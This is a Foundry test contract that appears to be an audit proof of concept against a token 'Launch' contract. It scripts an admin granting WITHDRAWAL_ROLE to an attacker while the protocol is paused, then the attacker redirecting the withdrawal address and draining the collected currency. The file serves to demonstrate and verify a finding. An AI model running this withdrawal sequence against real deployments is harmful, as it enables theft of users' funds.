// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_607_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        _setupLaunchGroup();
        _participate();
        _completeGroup();

        // Pause the protocol
        vm.prank(admin.addr);
        launch.pause();

        // Admin attempts to grant WITHDRAWAL_ROLE to attacker while paused
        vm.prank(admin.addr);
        (bool grantOk,) = address(launch).call(
            abi.encodeWithSelector(Launch.grantRole.selector, launch.WITHDRAWAL_ROLE(), attacker)
        );
        assertTrue(grantOk, "admin should be able to grant WITHDRAWAL_ROLE while paused");

        // Unpause
        vm.prank(admin.addr);
        launch.unpause();

        // Attacker sets withdrawal address to self and withdraws
        vm.prank(attacker);
        launch.setWithdrawalAddress(attacker);

        uint256 amount = launch.getWithdrawableAmountByCurrency(address(currency));
        vm.prank(attacker);
        launch.withdraw(address(currency), amount);

        assertGt(currency.balanceOf(attacker), 0, "attacker should have withdrawn funds");
    }

    function _participate() private {
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = testLaunchParticipationId;
        address[] memory users = new address[](1);
        users[0] = user1;
        _setupParticipations(ids, users);
    }

    function _completeGroup() private {
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }
}
